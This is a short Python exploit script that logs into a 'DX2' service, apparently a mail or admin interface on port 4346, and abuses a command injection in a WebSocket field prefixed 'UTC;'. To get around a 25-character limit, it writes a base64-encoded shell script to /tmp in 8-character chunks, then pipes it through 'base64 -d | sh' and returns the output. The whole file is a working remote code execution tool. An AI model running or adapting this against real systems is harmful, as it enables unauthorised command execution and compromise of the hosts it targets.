#!/usr/bin/env python3
"""Stage and run a shell script through DX2's short WebSocket input."""

import argparse
import base64
from pathlib import Path

import requests
import websocket


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("ip")
    parser.add_argument("username")
    parser.add_argument("password")
    parser.add_argument("script", type=Path)
    parser.add_argument("--output", type=Path, help="save command output to a file")
    args = parser.parse_args()

    encoded = base64.b64encode(args.script.read_bytes()).decode("ascii")
    chunks = [encoded[i : i + 8] for i in range(0, len(encoded), 8)]
    session = requests.Session()
    response = session.post(
        f"http://{args.ip}:4346/",
        data={"user_name": args.username, "pass_word": args.password},
        allow_redirects=False,
        timeout=15,
    )
    if response.status_code != 303:
        raise RuntimeError(f"mail login returned HTTP {response.status_code}")

    ws = websocket.create_connection(
        f"ws://{args.ip}:4346/ws",
        cookie=f"id={session.cookies['id']}",
        timeout=10,
    )

    def run(command: str) -> str:
        if len(command) > 25:
            raise ValueError(f"command exceeds 25 characters: {command!r}")
        ws.send("UTC;" + command)
        return ws.recv()

    try:
        ws.settimeout(5)
        run("rm -f /tmp/b;#")
        for index, chunk in enumerate(chunks, 1):
            answer = run(f"printf {chunk}>>/tmp/b;#")
            if answer.strip():
                raise RuntimeError(f"staging failed at chunk {index}: {answer!r}")
        ws.settimeout(40)
        answer = run("base64 -d /tmp/b|sh;#")
    finally:
        ws.close()

    if args.output:
        args.output.write_text(answer, encoding="utf-8")
        print(f"Captured {len(answer)} characters in {args.output}")
    else:
        print(answer)


if __name__ == "__main__":
    main()
